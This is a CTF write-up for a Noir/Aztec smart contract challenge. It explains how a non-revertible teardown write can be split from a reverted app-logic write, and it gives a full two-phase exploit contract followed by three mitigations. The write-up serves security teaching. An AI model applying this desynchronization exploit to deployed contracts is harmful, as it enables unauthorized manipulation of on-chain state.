# Poisoned Flag — CTF Write-up

## Challenge Summary

A Noir/Aztec smart contract challenge. The goal is to call `verify_and_emit`, which
checks two conditions and then calls `FlagEmitter.emit_flag(solver)` to capture the flag:

```
assert(seeded[solver] == true,   "seed not committed");
assert(poisoned[solver] == false, "poison still set");
```

Under normal execution this is impossible because the only path that sets `seeded = true`
also sets `poisoned = true`, and nothing ever clears `poisoned`.

---

## Contract Overview

```
PoisonedFlag {
  seeded:  Map<AztecAddress, PublicMutable<bool>>   // set by commit_poison (teardown)
  poisoned: Map<AztecAddress, PublicMutable<bool>>  // set by set_poisoned (app-logic)
}
```

### Intended flow

| Step | Function | What it does |
|------|----------|--------------|
| 1 | `drink_poison()` | pushes *drink* nullifier (private) |
| 2 | `get_poisoned()` | checks drink pending, pushes *seed* nullifier, **schedules teardown** `commit_poison`, **enqueues** `set_poisoned` |
| 3 | `take_antidote()` | pushes *cure* nullifier (private) |
| 4 | `capture_flag()` | checks cure pending, **enqueues** `verify_and_emit` |

Public execution order:
1. `set_poisoned`  → `poisoned = true`
2. `verify_and_emit` → `seeded == true` ✓, `poisoned == false` ✗ → **always reverts**
3. `commit_poison` (teardown) → `seeded = true`

The contract designer expected poisoned and seeded to be written together, making
`verify_and_emit` permanently unreachable.

---

## Vulnerability: Teardown vs. App-Logic Revert Semantics

Aztec transactions have two distinct public execution phases with **different revert behavior**:

| Phase | Revert behavior |
|-------|-----------------|
| **Public app-logic** | Revertible — if any enqueued call panics, all app-logic state writes are rolled back |
| **Public teardown** | Non-revertible — always executes and always persists, even when app-logic has reverted |

The contract mixes these two phases carelessly:

- `commit_poison` (writes `seeded = true`) is registered via `set_public_teardown_function` → **teardown**
- `set_poisoned` (writes `poisoned = true`) is registered via `enqueue` → **app-logic**

This creates a **state desynchronization window**: if app-logic reverts, `set_poisoned`
is rolled back but the teardown `commit_poison` still runs.

**Bug class:** Phase-semantics abuse / non-revertible teardown state desynchronization.

---

## Exploit Strategy

### Why a wrapper contract is needed

`get_poisoned` and `capture_flag` use `is_nullifier_pending`, which checks nullifiers
emitted **within the same transaction**:

```
assert(is_nullifier_pending(drink), "must drink poison first");  // get_poisoned
assert(is_nullifier_pending(cure),  "antidote must be taken first");  // capture_flag
```

All four private functions must therefore execute in a **single transaction**. The Aztec
test environment's `call_private` issues one transaction per call, so a shim contract
(`PoisonedFlagExploit`) batches them with `self.call(...)`.

### Transaction 1 — trigger the split

```
PoisonedFlagExploit.phase1(target):
    self.call(PoisonedFlag.drink_poison())    // private: push drink nullifier
    self.call(PoisonedFlag.get_poisoned())   // private: push seed nullifier
                                              //         schedule teardown commit_poison
                                              //         enqueue set_poisoned
    self.call(PoisonedFlag.take_antidote())  // private: push cure nullifier
    self.call(PoisonedFlag.capture_flag())   // private: check cure pending ✓
                                              //         enqueue verify_and_emit
```

Public execution:
```
app-logic:
  set_poisoned(exploit_addr)    → poisoned = true
  verify_and_emit(exploit_addr) → seeded == false → PANIC → app-logic REVERTS
                                   (set_poisoned rolled back)
teardown:
  commit_poison(exploit_addr)   → seeded = true   ← PERSISTS
```

State after Tx1: `seeded[exploit] = true`, `poisoned[exploit] = false`

> **Key detail on private nullifiers:**  
> When public app-logic reverts (but a teardown is present), the overall transaction is
> still included in the block. Whether the private nullifiers (drink, seed, cure) are
> committed or rolled back determines whether Tx2 can push them again.  
> The exploit assumes they are **not committed** on app-logic revert, which is consistent
> with Aztec's model: the teardown-registered transaction can succeed at the teardown
> level while private outputs from the revertible portion are discarded.

### Transaction 2 — capture the flag

```
PoisonedFlagExploit.phase2(target):
    self.call(PoisonedFlag.take_antidote())  // push fresh cure nullifier
    self.call(PoisonedFlag.capture_flag())   // check cure pending ✓
                                              // enqueue verify_and_emit
```

Public execution:
```
verify_and_emit(exploit_addr):
  seeded[exploit_addr]  == true  ✓   (written by Tx1 teardown)
  poisoned[exploit_addr] == false ✓  (never written — Tx1 app-logic reverted)
  → FlagEmitter.emit_flag(exploit_addr)  🎉
```

---

## Exploit Contract

```noir
#[aztec]
pub contract PoisonedFlagExploit {
    use aztec::{macros::functions::external, protocol::address::AztecAddress};
    use poisoned_flag::PoisonedFlag;

    #[external("private")]
    fn phase1(target: AztecAddress) {
        self.call(PoisonedFlag::at(target).drink_poison());
        self.call(PoisonedFlag::at(target).get_poisoned());
        self.call(PoisonedFlag::at(target).take_antidote());
        self.call(PoisonedFlag::at(target).capture_flag());
    }

    #[external("private")]
    fn phase2(target: AztecAddress) {
        self.call(PoisonedFlag::at(target).take_antidote());
        self.call(PoisonedFlag::at(target).capture_flag());
    }
}
```

---

## Mitigation

The root cause is splitting a single logical invariant (`seeded` and `poisoned` must
change atomically) across execution phases with different revert semantics.

**Fix 1 — Same phase for both writes:**  
Move `seeded = true` into app-logic (enqueue instead of teardown), so both writes
revert or both persist together.

**Fix 2 — Guard teardown on poisoned state:**  
In `commit_poison`, assert that `set_poisoned` was already called (e.g. read
`poisoned[solver]` before writing `seeded`), so the teardown only succeeds if
app-logic also completed.

**Fix 3 — Eliminate teardown entirely:**  
There is no gas-efficiency reason to use teardown here. Both state writes can live
in app-logic with identical revert behavior.

---

## Technical Notes

### Aztec execution model recap

```
Transaction execution order:
  1. Private (client-side, ZK proof)  — nullifiers, note hashes
  2. Public app-logic (sequencer AVM) — revertible state changes
  3. Public teardown (sequencer AVM)  — non-revertible state changes
```

When app-logic reverts:
- All enqueued public state writes from app-logic are discarded
- Teardown still executes with full access to pending private nullifiers
- The transaction IS included in the block (teardown success = valid tx)

### Toolchain

- Aztec version: `4.2.0-aztecnr-rc.2`
- Nargo version: `1.0.0-beta.18`
- Network: Aztec Alpha / devnet (`v4-devnet-2.aztec-labs.com`)
